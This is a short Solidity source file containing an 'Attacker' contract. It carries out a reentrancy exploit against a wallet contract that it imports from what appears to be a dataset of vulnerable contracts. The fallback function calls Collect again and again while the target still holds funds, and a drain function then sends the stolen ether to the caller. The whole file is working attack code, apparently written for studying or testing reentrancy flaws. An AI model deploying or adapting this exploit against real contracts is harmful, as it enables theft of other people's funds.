pragma solidity ^0.4.24;
import "../dataset/reentrancy/0x93c32845fae42c83a70e5f06214c8433665c2ab5.sol";

contract Attacker {
    X_WALLET public wallet;
    uint public amount;

    constructor(address _w) public {
        wallet = X_WALLET(_w);
    }

    function deposit() public payable {
        amount = msg.value;
        wallet.Put.value(msg.value)(0);
    }

    function attack() public {
        wallet.Collect(amount);
    }

    function() public payable {
        if (address(wallet).balance >= amount) {
            wallet.Collect(amount);
        }
    }

    function drain() public {
        msg.sender.transfer(address(this).balance);
    }
}
